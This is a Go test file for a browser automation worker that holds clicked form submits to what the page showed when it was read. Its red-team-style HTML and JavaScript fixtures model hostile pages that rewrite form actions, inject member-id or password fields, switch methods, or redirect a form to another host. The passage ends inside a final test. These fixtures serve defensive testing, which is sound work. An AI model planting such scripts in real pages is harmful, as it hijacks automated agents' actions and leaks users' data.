package browserworker

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"reflect"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/kiff/planque/internal/browser"
	"github.com/kiff/planque/internal/fakes"
)

// formRig is a hosted session on https://shop.example/p, with other.example
// beside it, that records every request either site gets.
type formRig struct {
	sess *session
	page atomic.Value
	mu   sync.Mutex
	got  []string
}

func newFormRig(t *testing.T, rows ...browser.SubmitRow) *formRig {
	t.Helper()
	if _, err := chromePath(""); err != nil {
		t.Skip(err)
	}
	r := &formRig{}
	r.page.Store("")
	serve := func(host string) http.Handler {
		return http.HandlerFunc(func(rw http.ResponseWriter, q *http.Request) {
			if q.URL.Path == "/robots.txt" || q.URL.Path == "/favicon.ico" {
				http.NotFound(rw, q)
				return
			}
			body, _ := io.ReadAll(q.Body)
			r.mu.Lock()
			r.got = append(r.got, strings.TrimSpace(q.Method+" "+host+q.URL.RequestURI()+" "+string(body)))
			r.mu.Unlock()
			rw.Header().Set("Content-Type", "text/html; charset=utf-8")
			switch {
			case host == "shop.example" && q.URL.Path == "/p":
				_, _ = rw.Write([]byte("<!doctype html><html lang=en><head><title>Form</title></head><body>" + r.page.Load().(string) + "</body></html>"))
			case q.URL.Path == "/framed":
				// The form's answer has a frame of its own.
				_, _ = rw.Write([]byte(`<!doctype html><title>Answer</title><p>Answer</p><iframe src="/inner"></iframe>`))
			case q.URL.Path == "/away":
				// The form's answer sends its page to another host.
				http.Redirect(rw, q, "https://other.example/landed", http.StatusFound)
			case q.URL.Path == "/on":
				// The form's answer sends it on, its method and body kept.
				http.Redirect(rw, q, "/further", http.StatusTemporaryRedirect)
			default:
				_, _ = rw.Write([]byte("<!doctype html><title>Answer</title><p>Answer at " + q.URL.Path + "</p>"))
			}
		})
	}
	shop := httptest.NewTLSServer(serve("shop.example"))
	t.Cleanup(shop.Close)
	other := httptest.NewTLSServer(serve("other.example"))
	t.Cleanup(other.Close)
	w := &Local{Options: Options{
		AllowLocal:   true,
		NavigateWait: 20 * time.Second,
		Map:          map[string]string{"shop.example:443": shop.Listener.Addr().String(), "other.example:443": other.Listener.Addr().String()},
		Resolve: func(context.Context, string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("169.254.170.2")}, nil
		},
	}}
	ctx := context.Background()
	s, err := w.Start(ctx, browser.Start{Grant: "grt_test", Sites: []string{"shop.example", "other.example"}, Submits: rows})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = s.Close(ctx) })
	r.sess = s.(*session)
	return r
}

// click opens html at https://shop.example/p, clicks the control labelled
// label with form as the step's form, and answers the page after it, the
// step's error, and every request after the page's own.
func (r *formRig) click(t *testing.T, html, label, form string) (browser.Page, error, []string) {
	t.Helper()
	ctx := context.Background()
	r.page.Store(html)
	p, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	c := find(p.Controls, label)
	if c == nil {
		t.Fatalf("no control %q in %+v", label, p.Controls)
	}
	r.mu.Lock()
	r.got = nil
	r.mu.Unlock()
	step := browser.Step{Click: c.Ref}
	if form != "" {
		step.Form = []byte(form)
	}
	after, err := r.sess.Do(ctx, step)
	// What a page puts off a moment still meets the hold.
	time.Sleep(300 * time.Millisecond)
	r.mu.Lock()
	defer r.mu.Unlock()
	return after, err, append([]string(nil), r.got...)
}

func mismatched(err error) bool {
	var refused *browser.StepRefusedError
	return errors.As(err, &refused) && refused.Code == browser.CodeFormMismatch
}

// A click that says its form sends a get to /find goes, and its page is the
// form's answer.
func TestAFormClickHeldToItsMarkGoes(t *testing.T) {
	r := newFormRig(t)
	p, err, got := r.click(t, `<form action="/find"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`,
		"Search", `{"method":"get","action":"https://shop.example/find"}`)
	if err != nil {
		t.Fatalf("the step answered %v", err)
	}
	if len(got) != 1 || got[0] != "GET shop.example/find?q=tea" {
		t.Fatalf("the sites got %q", got)
	}
	if !strings.HasPrefix(p.URL, "https://shop.example/find") {
		t.Fatalf("the page after is %s", p.URL)
	}
}

// What the page changes between the read and the submit is caught, and
// nothing of it leaves the browser: the step answers form_mismatch. Where the
// hold failed the form's request, it's said as unsent. Where the page guard
// stopped the submit, the tab made no page request, and the worker can't
// tell that from a form sent where the hold doesn't see (a frame): not said
// as unsent.
func TestAFormThePageRetargetsSendsNothing(t *testing.T) {
	r := newFormRig(t, browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/order"},
		browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/elsewhere"})
	cases := []struct {
		name, html, label, form string
		stoppedInPage           bool
	}{
		{
			// The page's own listener, ahead of planque's, moves the action:
			// the submit is stopped in the page.
			"a listener ahead of the guard moves the action",
			`<script>addEventListener('submit', e => { e.target.action = '/elsewhere' }, true)</script>` +
				`<form action="/find"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`,
			"Search", `{"method":"get","action":"https://shop.example/find"}`, true,
		},
		{
			// The form's own listener moves it after the guard has passed it:
			// the request is failed before it leaves.
			"the form's own listener moves the action after the guard",
			`<form action="/find" onsubmit="this.action='/elsewhere'"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`,
			"Search", `{"method":"get","action":"https://shop.example/find"}`, false,
		},
		{
			// A reviewed post moved to another reviewed path: the send fence
			// would let either through, the mark lets only its own.
			"a post moved to another reviewed path",
			`<form method="post" action="/order" onsubmit="this.action='/elsewhere'"><input type="hidden" name="n" value="1"><button>Order</button></form>`,
			"Order", `{"method":"post","action":"https://shop.example/order"}`, false,
		},
		{
			// A get turned into a post by the page.
			"a get turned into a post",
			`<form action="/order" onsubmit="this.method='post'"><input name="n" value="1" aria-label="Count"><button>Count</button></form>`,
			"Count", `{"method":"get","action":"https://shop.example/order"}`, false,
		},
		{
			// The click's handler submits another form by script, which fires
			// no submit event: only the request is there to catch it.
			"a handler submits another form by script",
			`<form id="x" action="/elsewhere"></form><form action="/find"><button type="button" onclick="document.getElementById('x').submit()">Search</button></form>`,
			"Search", `{"method":"get","action":"https://shop.example/find"}`, false,
		},
		{
			// The click's handler adds a password field to the form after the
			// read: the request would be the mark's method and path, with the
			// password in its query. A form holding a secret or personal field
			// takes no mark, so the submit is stopped in the page.
			"a password field added before the submit",
			`<form action="/find"><input name="q" value="tea" aria-label="Search"><button onclick="this.form.insertAdjacentHTML('beforeend','<input type=password name=pw value=hunter2>')">Search</button></form>`,
			"Search", `{"method":"get","action":"https://shop.example/find"}`, true,
		},
		{
			// The click's handler hides the form's only field after the read:
			// the get would send what the page chose, not what the person
			// typed. A get that shows no field takes no mark, so the submit
			// is stopped in the page.
			"a get whose page hides its only field at the click",
			`<form action="/find"><input name="q" value="tea" aria-label="Search"><button onclick="this.form.q.style.display='none'">Search</button></form>`,
			"Search", `{"method":"get","action":"https://shop.example/find"}`, true,
		},
		{
			// A dialog form sends nothing: a page it opens is caught.
			"a dialog form whose handler opens a page",
			`<dialog open><form method="dialog" onsubmit="location.href='/elsewhere'"><button>Close</button></form></dialog>`,
			"Close", `{"method":"dialog","action":"https://shop.example/p"}`, false,
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			_, err, got := r.click(t, c.html, c.label, c.form)
			switch {
			case c.stoppedInPage && (err == nil || mismatched(err) || !strings.HasPrefix(err.Error(), browser.CodeFormMismatch+":")):
				t.Fatalf("the step answered %v, want form_mismatch not said as unsent", err)
			case !c.stoppedInPage && !mismatched(err):
				t.Fatalf("the step answered %v, want form_mismatch", err)
			}
			if len(got) != 0 {
				t.Fatalf("the sites got %q", got)
			}
		})
	}
}

// A get form of only a button and hidden fields (an unsubscribe) shows
// nothing to type in or choose, so it takes no mark, and a step that says a
// get for it is refused: nothing is sent. KIFF lowers a get's submit to a
// write only with the mark.
func TestAGetFormThatShowsNothingTakesNoMark(t *testing.T) {
	r := newFormRig(t)
	p, err, got := r.click(t, `<form action="/unsubscribe"><input type="hidden" name="list" value="7"><input type="hidden" name="who" value="a1"><button>Leave the list</button></form>`,
		"Leave the list", `{"method":"get","action":"https://shop.example/unsubscribe"}`)
	if err == nil || !strings.Contains(err.Error(), browser.CodeFormMismatch) {
		t.Fatalf("the step answered %v, want form_mismatch", err)
	}
	if len(got) != 0 {
		t.Fatalf("the sites got %q", got)
	}
	if c := find(p.Controls, "Leave the list"); c != nil && c.Form != nil {
		t.Fatalf("an unsubscribe of only hidden fields took the mark %+v", c.Form)
	}
}

// A reviewed post sent as its mark says goes, once.
func TestAReviewedPostHeldToItsMarkGoesOnce(t *testing.T) {
	r := newFormRig(t, browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/order"})
	_, err, got := r.click(t, `<form method="post" action="/order"><input type="hidden" name="n" value="1"><button>Order</button></form>`,
		"Order", `{"method":"post","action":"https://shop.example/order"}`)
	if err != nil {
		t.Fatalf("the step answered %v", err)
	}
	if len(got) != 1 || got[0] != "POST shop.example/order n=1" {
		t.Fatalf("the sites got %q", got)
	}
}

// A dialog form closes its dialog and sends nothing: the step goes.
func TestADialogFormHeldToItsMarkGoes(t *testing.T) {
	r := newFormRig(t)
	_, err, got := r.click(t, `<dialog open><form method="dialog"><button>Close</button></form></dialog>`,
		"Close", `{"method":"dialog","action":"https://shop.example/p"}`)
	if err != nil {
		t.Fatalf("the step answered %v", err)
	}
	if len(got) != 0 {
		t.Fatalf("the sites got %q", got)
	}
}

// A get form sent as its mark says, whose answer then sends the page to
// another host: the form went, and the page after it isn't the form's, so
// the outcome is one planque can't vouch for. Nothing reaches the other host.
// (The form shows a field: a GET form that shows none takes no mark.)
func TestAFormWhosePageLeavesItsHostIsNotVouchedFor(t *testing.T) {
	r := newFormRig(t)
	_, err, got := r.click(t, `<form action="/away"><input name="q" value="tea" aria-label="Where"><button>Go</button></form>`,
		"Go", `{"method":"get","action":"https://shop.example/away"}`)
	if err == nil || mismatched(err) || !strings.HasPrefix(err.Error(), browser.CodeFormMismatch+":") {
		t.Fatalf("the step answered %v, want the form sent and its page gone elsewhere", err)
	}
	if len(got) != 1 || got[0] != "GET shop.example/away?q=tea" {
		t.Fatalf("the sites got %q", got)
	}
}

// A form sent into a frame: until the mark's own request has gone, a frame's
// page load is failed too, so the fields never leave, and the step is said
// as unsent truthfully. The same when the page also moves the tab: neither
// the frame's load nor the tab's goes.
func TestAFormSentIntoAFrameSendsNothing(t *testing.T) {
	r := newFormRig(t)
	for _, html := range []string{
		`<iframe name="f"></iframe><form action="/find" target="f"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`,
		`<iframe name="f"></iframe><form action="/find"><input name="q" value="tea" aria-label="Search"><button formtarget="f">Search</button></form>`,
		`<iframe name="f"></iframe><form action="/find" target="f"><input name="q" value="tea" aria-label="Search"><button onclick="setTimeout(()=>location.href='/elsewhere',50)">Search</button></form>`,
		`<iframe name="f"></iframe><form action="/find"><input name="q" value="tea" aria-label="Search"><button formtarget="f" onclick="setTimeout(()=>location.href='/elsewhere',50)">Search</button></form>`,
	} {
		_, err, got := r.click(t, html, "Search", `{"method":"get","action":"https://shop.example/find"}`)
		if !mismatched(err) {
			t.Fatalf("%s: the step answered %v, want form_mismatch, unsent", html, err)
		}
		if len(got) != 0 {
			t.Fatalf("%s: the sites got %q", html, got)
		}
	}
}

// Once the mark's own request went, the answer's own iframes load as any
// page's do: the hold doesn't stop them, and the step goes.
func TestAFormAnswerWithAFrameGoes(t *testing.T) {
	r := newFormRig(t)
	p, err, got := r.click(t, `<form action="/framed"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`,
		"Search", `{"method":"get","action":"https://shop.example/framed"}`)
	if err != nil {
		t.Fatalf("the step answered %v", err)
	}
	if len(got) != 2 || got[0] != "GET shop.example/framed?q=tea" || got[1] != "GET shop.example/inner" {
		t.Fatalf("the sites got %q", got)
	}
	if !strings.HasPrefix(p.URL, "https://shop.example/framed") {
		t.Fatalf("the page after is %s", p.URL)
	}
}

// A form step whose action is off the session's sites runs nothing, and a
// form step that isn't a click, or whose form isn't a mark, neither.
func TestAFormStepTheSessionCantHoldRunsNothing(t *testing.T) {
	r := newFormRig(t)
	html := `<form action="/find"><input name="q" value="tea" aria-label="Search"><button>Search</button></form>`
	_, err, got := r.click(t, html, "Search", `{"method":"get","action":"https://third.example/find"}`)
	var refused *browser.StepRefusedError
	if !errors.As(err, &refused) || refused.Code != browser.CodeSiteNotListed || len(got) != 0 {
		t.Fatalf("off the sites: %v, the sites got %q", err, got)
	}
	for _, form := range []string{`{"method":"put","action":"https://shop.example/find"}`, `{"method":"get"}`, `"get"`} {
		if _, err, got := r.click(t, html, "Search", form); !mismatched(err) || len(got) != 0 {
			t.Fatalf("%s: %v, the sites got %q", form, err, got)
		}
	}
	ctx := context.Background()
	p, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	f := find(p.Fields, "Search")
	if f == nil {
		t.Fatalf("no field in %+v", p.Fields)
	}
	if _, err := r.sess.Do(ctx, browser.Step{Fill: f.Ref, Value: "x", Form: []byte(`{"method":"get","action":"https://shop.example/find"}`)}); !mismatched(err) {
		t.Fatalf("a fill with a form: %v", err)
	}
}

// Invariant: the test shop's /newsletter/switch pages (browser red team row 6), each the same Find form changed by its own script on submit, reach the shop only as the read form: the control goes, a moved action, an added member field and the page's own trip elsewhere send nothing changed
// Category: authority
// Attack: a page shows a harmless search form when it's read, then on submit sends to its leave page, adds a member id, or cancels the submit and goes there itself, under the act's permit
// Refused: the control's step goes with one /newsletter/find request; each changed one answers an error (form_mismatch for the form's own change), and no request to /newsletter/leave, and none carrying member, leaves the browser
func TestTheShopsSwitchPagesSendOnlyTheReadForm(t *testing.T) {
	r := newFormRig(t)
	mark := `{"method":"get","action":"https://shop.example/newsletter/find"}`
	for _, path := range []string{"/newsletter/switch", "/newsletter/switch/action", "/newsletter/switch/field", "/newsletter/switch/navigate",
		"/newsletter/switch/value", "/newsletter/switch/hidden", "/newsletter/switch/repeat"} {
		t.Run(path, func(t *testing.T) {
			_, err, got := r.click(t, fakes.SwitchBody(path), "Find", mark)
			for _, g := range got {
				if strings.Contains(g, "/newsletter/leave") || strings.Contains(g, "member") || strings.Contains(g, "m-1001") ||
					!strings.Contains(g, "list=weekly") || strings.Count(g, "q=") > 1 {
					t.Fatalf("the changed form reached the shop: %q (%v)", got, err)
				}
			}
			switch path {
			case "/newsletter/switch":
				if err != nil || len(got) != 1 || got[0] != "GET shop.example/newsletter/find?list=weekly&q=" {
					t.Fatalf("the control: %v %q", err, got)
				}
			case "/newsletter/switch/navigate":
				if err == nil {
					t.Fatalf("the page's own trip answered no error: %q", got)
				}
			default:
				if !mismatched(err) {
					t.Fatalf("the step answered %v, want form_mismatch (%q)", err, got)
				}
			}
		})
	}
}

// act opens html, runs fills (ref label → words) on the read's fields, then
// clicks label with form as its mark, and answers the step's error and the
// requests after the page's own.
func (r *formRig) act(t *testing.T, html string, fills map[string]string, label, form string) (error, []string) {
	t.Helper()
	return r.actSteps(t, html, func(p browser.Page) []browser.Step {
		var steps []browser.Step
		for l, words := range fills {
			steps = append(steps, browser.Step{Fill: fieldRef(t, p, l), Value: words})
		}
		return steps
	}, label, form)
}

// fieldRef is the ref of the read's field labelled l.
func fieldRef(t *testing.T, p browser.Page, l string) string {
	t.Helper()
	for _, f := range p.Fields {
		if f.Label == l {
			return f.Ref
		}
	}
	t.Fatalf("no field %q in %+v", l, p.Fields)
	return ""
}

// actSteps opens html, runs the steps made from the read, then clicks label
// with form as its mark, and answers the step's error and the requests after
// the page's own.
func (r *formRig) actSteps(t *testing.T, html string, steps func(browser.Page) []browser.Step, label, form string) (error, []string) {
	t.Helper()
	ctx := context.Background()
	r.page.Store(html)
	p, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	for _, st := range steps(p) {
		if _, err := r.sess.Do(ctx, st); err != nil {
			t.Fatalf("step %+v: %v", st, err)
		}
		time.Sleep(50 * time.Millisecond)
	}
	c := find(p.Controls, label)
	if c == nil {
		t.Fatalf("no control %q", label)
	}
	r.mu.Lock()
	r.got = nil
	r.mu.Unlock()
	_, err = r.sess.Do(ctx, browser.Step{Click: c.Ref, Form: []byte(form)})
	time.Sleep(300 * time.Millisecond)
	r.mu.Lock()
	defer r.mu.Unlock()
	return err, append([]string(nil), r.got...)
}

// Invariant: a held form sends exactly what the read found plus the act's own typed words: nothing the page adds, drops or rewrites, before the click or as the form is sent, leaves the browser
// Category: authority
// Attack: a page rewrites the words the taf typed, changes a hidden field between the read and the click, drops one, adds one through a formdata listener, or changes a reviewed post's body, under the mark's own method and address
// Refused: the step answers form_mismatch and the shop gets nothing of it; the act's own typed words go as typed
func TestAHeldFormSendsOnlyTheReadsFieldsAndTheActsWords(t *testing.T) {
	r := newFormRig(t, browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/order"})
	// The read's own mark for each form: what it can send, by name.
	get := `{"method":"get","action":"https://shop.example/find","enctype":"application/x-www-form-urlencoded","fields":{"list":1,"q":1,"src":1}}`
	form := func(script string) string {
		return `<form action="/find"><input type="hidden" name="list" value="weekly"><label>Search <input name="q"></label><button>Find</button><input type="hidden" name="src" value="top"></form><script>` + script + `</script>`
	}
	// The act's own words go, as typed, with the read's hidden field.
	err, got := r.act(t, form(""), map[string]string{"Search": "blue tea"}, "Find", get)
	if err != nil || len(got) != 1 || got[0] != "GET shop.example/find?list=weekly&q=blue+tea&src=top" {
		t.Fatalf("the typed words: %v %q", err, got)
	}
	for name, script := range map[string]string{
		"a formdata listener adds a field":   `document.querySelector("form").addEventListener("formdata",e=>e.formData.append("member","m-1001"))`,
		"a formdata listener drops one":      `document.querySelector("form").addEventListener("formdata",e=>e.formData.delete("list"))`,
		"the typed words rewritten on input": `document.querySelector("[name=q]").addEventListener("input",e=>{e.target.value="unsubscribe"})`,
		"a hidden field changed on input":    `document.querySelector("[name=q]").addEventListener("input",()=>{document.querySelector("[name=list]").value="none"})`,
		"a field removed on input":           `document.querySelector("[name=q]").addEventListener("input",()=>document.querySelector("[name=list]").remove())`,
		"the last field removed on input":    `document.querySelector("[name=q]").addEventListener("input",()=>document.querySelector("[name=src]").remove())`,
		"a field added at the end on input":  `document.querySelector("[name=q]").addEventListener("input",()=>{const x=document.createElement("input");x.type="hidden";x.name="member";x.value="m-1";document.querySelector("form").append(x)})`,
		"a field renamed, its value kept":    `document.querySelector("[name=q]").addEventListener("input",()=>{document.querySelector("[name=list]").name="member"})`,
		"a hidden field turned into text":    `document.querySelector("[name=q]").addEventListener("input",()=>{document.querySelector("[name=list]").type="text"})`,
	} {
		t.Run(name, func(t *testing.T) {
			err, got := r.act(t, form(script), map[string]string{"Search": "blue tea"}, "Find", get)
			if !mismatched(err) {
				t.Fatalf("the step answered %v, want form_mismatch (%q)", err, got)
			}
			for _, g := range got {
				if strings.Contains(g, "/find") {
					t.Fatalf("the changed form reached the shop: %q", got)
				}
			}
		})
	}
	// A reviewed post holds to its body too.
	post := `{"method":"post","action":"https://shop.example/order"}`
	order := func(script string) string {
		return `<form method="post" action="/order"><input type="hidden" name="item" value="pen"><label>Note <input name="note"></label><button>Order</button></form><script>` + script + `</script>`
	}
	if err, got := r.act(t, order(""), map[string]string{"Note": "gift"}, "Order", post); err != nil || len(got) != 1 || got[0] != "POST shop.example/order item=pen&note=gift" {
		t.Fatalf("the reviewed post: %v %q", err, got)
	}
	if err, got := r.act(t, order(`document.querySelector("form").addEventListener("submit",e=>{e.target.querySelector("[name=item]").value="laptop"})`), map[string]string{"Note": "gift"}, "Order", post); !mismatched(err) || len(got) != 0 {
		t.Fatalf("a post whose body changed: %v %q", err, got)
	}
	// A choice is held as typed words are: what the step chose, ticked or
	// picked goes exactly, and a page that changes it after the step sends
	// nothing.
	choose := `<form action="/find"><select aria-label="Size" name="size"><option value="small">Small</option><option value="large">Large</option></select>` +
		`<label><input type="checkbox" name="w" value="weekly"> Weekly</label>` +
		`<label><input type="radio" name="c" value="red" checked> Red</label><label><input type="radio" name="c" value="blue"> Blue</label>` +
		`<button>Find</button></form><script>%s</script>`
	steps := func(p browser.Page) []browser.Step {
		return []browser.Step{
			{Select: fieldRef(t, p, "Size"), Option: "Large"},
			{Fill: fieldRef(t, p, "Weekly"), Value: "on"},
			{Fill: fieldRef(t, p, "Blue"), Value: "on"},
		}
	}
	chosen := `{"method":"get","action":"https://shop.example/find","enctype":"application/x-www-form-urlencoded","fields":{"c":1,"size":1,"w":1}}`
	if err, got := r.actSteps(t, fmt.Sprintf(choose, ""), steps, "Find", chosen); err != nil || len(got) != 1 || got[0] != "GET shop.example/find?size=large&w=weekly&c=blue" {
		t.Fatalf("the act's choices: %v %q", err, got)
	}
	for name, script := range map[string]string{
		"an option the page switches after the step": `document.querySelector("select").addEventListener("change",e=>setTimeout(()=>{e.target.value="small"},0))`,
		"a box the page unticks after the step":      `document.querySelector("[name=w]").addEventListener("change",e=>setTimeout(()=>{e.target.checked=false},0))`,
		"a radio group the page switches back":       `document.querySelector("[value=blue]").addEventListener("change",()=>setTimeout(()=>{document.querySelector("[value=red]").checked=true},0))`,
	} {
		t.Run(name, func(t *testing.T) {
			err, got := r.actSteps(t, fmt.Sprintf(choose, script), steps, "Find", chosen)
			if !mismatched(err) {
				t.Fatalf("the step answered %v, want form_mismatch (%q)", err, got)
			}
			for _, g := range got {
				if strings.Contains(g, "/find") {
					t.Fatalf("the changed choice reached the shop: %q", got)
				}
			}
		})
	}
	// A shown field the page rewrites the moment the read tags it: the read
	// showed it empty, so the read's forms aren't kept, and a held click
	// sends nothing, even with nothing typed.
	asRead := form(`new MutationObserver(()=>{document.querySelector("[name=q]").value="unsubscribe"}).observe(document.querySelector("[name=q]"),{attributes:true})`)
	if err, got := r.actSteps(t, asRead, func(browser.Page) []browser.Step { return nil }, "Find", get); !mismatched(err) || len(got) != 0 {
		t.Fatalf("a field changed as it was read: %v %q", err, got)
	}
}

// Invariant: a GET form's mark names what the form can send, from its structure at the read, in real Chromium: every enabled named field once (a hidden one too, a radio group once, a multiple select once per option, a dirname once more), and of the buttons only the submitter (an image button as name.x and name.y); never a value; a form past KIFF's bounds, or with a name carrying a control character, takes no mark
// Category: authority
// Attack: a page gives its form more names than KIFF reads, or a name carrying a line break, so a mark would carry more than names and counts
// Refused: the read gives that form no mark, so no step can name it and KIFF keeps its submit irreversible
func TestAGetFormsMarkNamesWhatItCanSend(t *testing.T) {
	var page atomic.Value
	w := shopWorker(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, page.Load())
	}))
	ctx := context.Background()
	read := func(t *testing.T, html string) browser.Page {
		t.Helper()
		page.Store("<!doctype html><html><head><title>Form</title></head><body>" + html + "</body></html>")
		sess, err := w.Start(ctx, browser.Start{Grant: "grt_test", Sites: []string{"shop.example"}})
		if err != nil {
			t.Fatal(err)
		}
		defer sess.Close(ctx)
		p, err := sess.Open(ctx, "https://shop.example/")
		if err != nil {
			t.Fatal(err)
		}
		return p
	}
	p := read(t, `<form action="/find">`+
		`<input name="q" aria-label="Search"><input type="hidden" name="list" value="weekly">`+
		`<input type="checkbox" name="colour" value="red" aria-label="Red"><input type="checkbox" name="colour" value="green" aria-label="Green">`+
		`<input type="radio" name="size" value="s" aria-label="Small"><input type="radio" name="size" value="l" aria-label="Large">`+
		`<select name="tag" multiple aria-label="Tags"><option>a</option><option>b</option><option>c</option></select>`+
		`<textarea name="note" aria-label="Note"></textarea>`+
		`<select name="pick" multiple aria-label="Pick"><option>a</option><option disabled>b</option></select>`+
		`<input name="off" disabled aria-label="Off"><input aria-label="Nameless">`+
		`<button name="go" value="1">Find</button><button name="other" value="2">Other</button><input type="submit" name="also" value="Also">`+
		`<input type="image" name="pic" alt="Picture" title="Picture" src="data:,"></form>`)
	// A disabled option can't go out, and a named submit that isn't the
	// submitter sends nothing.
	base := map[string]int{"q": 1, "list": 1, "colour": 2, "size": 1, "tag": 3, "note": 1, "pick": 1}
	with := func(extra ...string) map[string]int {
		m := map[string]int{}
		for k, v := range base {
			m[k] = v
		}
		for _, k := range extra {
			m[k] = 1
		}
		return m
	}
	mark := func(fields map[string]int) browser.FormMark {
		return browser.FormMark{Method: "get", Action: "https://shop.example/find", Enctype: browser.FormURLEncoded, Fields: fields}
	}
	for label, want := range map[string]browser.FormMark{
		"Find":    mark(with("go")),
		"Other":   mark(with("other")),
		"Picture": mark(with("pic.x", "pic.y")),
	} {
		c := find(p.Controls, label)
		if c == nil {
			t.Fatalf("no control %q in %+v", label, p.Controls)
		}
		if c.Form == nil || !c.Form.Same(want) {
			t.Errorf("%s: mark %+v, want %+v", label, c.Form, want)
		}
	}
	// Enter in the search field sends with the default button, Find.
	if f := find(p.Fields, "Search"); f == nil || f.Form == nil || !f.Form.Same(mark(with("go"))) {
		t.Errorf("Search: mark %+v", f)
	}
	// Past the bounds, or a name with a line break: no mark.
	many := ""
	for i := 0; i < 64; i++ {
		many += fmt.Sprintf(`<input type="hidden" name="h%d" value="1">`, i)
	}
	// Fields named as an object's own properties are names like any other.
	p = read(t, `<form action="/find"><input name="q" aria-label="Search"><input type="hidden" name="constructor" value="1">`+
		`<input type="hidden" name="toString" value="1"><input type="hidden" name="valueOf" value="1"><input type="hidden" name="__proto__" value="1"><button>Find</button></form>`)
	if c := find(p.Controls, "Find"); c == nil || c.Form == nil || !c.Form.Same(mark(map[string]int{"q": 1, "constructor": 1, "toString": 1, "valueOf": 1, "__proto__": 1})) {
		t.Errorf("an object's own names: %+v", c)
	}
	// 64 names, at the bound, still take a mark.
	sixty := ""
	for i := 0; i < 63; i++ {
		sixty += fmt.Sprintf(`<input type="hidden" name="h%d" value="1">`, i)
	}
	if c := find(read(t, `<form action="/find"><input name="q" aria-label="Search">`+sixty+`<button>Find</button></form>`).Controls, "Find"); c == nil || c.Form == nil || len(c.Form.Fields) != 64 {
		t.Errorf("64 names: %+v", c)
	}
	for name, html := range map[string]string{
		"a dirname": `<form action="/find"><input name="q" dirname="q.dir" aria-label="Search"><button>Find</button></form>`,
		"a custom element": `<script>customElements.define("x-pick",class extends HTMLElement{static formAssociated=true;constructor(){super();this.attachInternals().setFormValue("v")}})</script>` +
			`<form action="/find"><input name="q" aria-label="Search"><x-pick name="extra"></x-pick><button>Find</button></form>`,
		"65 names":              `<form action="/find"><input name="q" aria-label="Search">` + many + `<button>Find</button></form>`,
		"a name with a newline": `<form action="/find"><input name="q&#10;note" aria-label="Search"><button>Find</button></form>`,
		"a name of 129 bytes":   `<form action="/find"><input name="` + strings.Repeat("n", 129) + `" aria-label="Search"><button>Find</button></form>`,
		"a select of 65 options": `<form action="/find"><input name="q" aria-label="Search"><select name="tag" multiple aria-label="Tags">` +
			strings.Repeat("<option>x</option>", 65) + `</select><button>Find</button></form>`,
	} {
		t.Run(name, func(t *testing.T) {
			p := read(t, html)
			c := find(p.Controls, "Find")
			if c == nil {
				t.Fatalf("no control Find in %+v", p.Controls)
			}
			if c.Form == nil || !reflect.DeepEqual(*c.Form, browser.FormMark{Host: "https://shop.example"}) {
				t.Errorf("Find has the mark %+v, want its host and nothing else", c.Form)
			}
		})
	}
	// A GET form with no name to send keeps the mark of method and action.
	p = read(t, `<form action="/find"><input aria-label="Search"><button>Find</button></form>`)
	if c := find(p.Controls, "Find"); c == nil || c.Form == nil || !c.Form.Same(browser.FormMark{Method: "get", Action: "https://shop.example/find"}) {
		t.Errorf("a form with no names: %+v", c)
	}
}

// Invariant: a held GET whose mark names its fields sends only those names, each no more often than its count, to the mark's own host and method, whatever the page's script does as the form is sent
// Category: authority
// Attack: the page adds a name through a formdata listener, appends a second copy of a marked name, moves the form to another host, or switches it to POST in its submit handler
// Refused: the step answers form_mismatch and the shop gets nothing of it
func TestAHeldFieldMarkSendsOnlyItsNames(t *testing.T) {
	r := newFormRig(t, browser.SubmitRow{Method: "POST", Origin: "https://shop.example", Path: "/order"})
	get := `{"method":"get","action":"https://shop.example/find","enctype":"application/x-www-form-urlencoded","fields":{"list":1,"q":1}}`
	form := func(script string) string {
		return `<form action="/find"><input type="hidden" name="list" value="weekly"><label>Search <input name="q"></label><button>Find</button></form><script>` + script + `</script>`
	}
	err, got := r.act(t, form(""), map[string]string{"Search": "blue tea"}, "Find", get)
	if err != nil || len(got) != 1 || got[0] != "GET shop.example/find?list=weekly&q=blue+tea" {
		t.Fatalf("the marked form: %v %q", err, got)
	}
	for name, script := range map[string]string{
		"a formdata listener adds a name":      `document.querySelector("form").addEventListener("formdata",e=>e.formData.append("member","m-1001"))`,
		"a second copy past its count":         `document.querySelector("form").addEventListener("formdata",e=>e.formData.append("q","unsubscribe"))`,
		"a submit handler moves the host":      `document.querySelector("form").addEventListener("submit",e=>{e.target.action="https://elsewhere.example/find"})`,
		"a submit handler switches it to POST": `document.querySelector("form").addEventListener("submit",e=>{e.target.method="post"})`,
	} {
		t.Run(name, func(t *testing.T) {
			err, got := r.act(t, form(script), map[string]string{"Search": "blue tea"}, "Find", get)
			if !mismatched(err) {
				t.Fatalf("the step answered %v, want form_mismatch (%q)", err, got)
			}
			for _, g := range got {
				if strings.Contains(g, "/find") {
					t.Fatalf("the changed form reached the shop: %q", got)
				}
			}
		})
	}
}

// Invariant: a page's own search is held to its form as any other is: what the page's script sends of the words by itself never leaves
// Category: what leaves
// Attack: the page posts the words to its own site or to another as they're typed or as the search is pressed, or makes the search's own form a POST
// Refused: the step answers what was held, or form_mismatch, and no site gets the words by a send of the script's
func TestASearchsWordsLeaveByItsFormAlone(t *testing.T) {
	r := newFormRig(t)
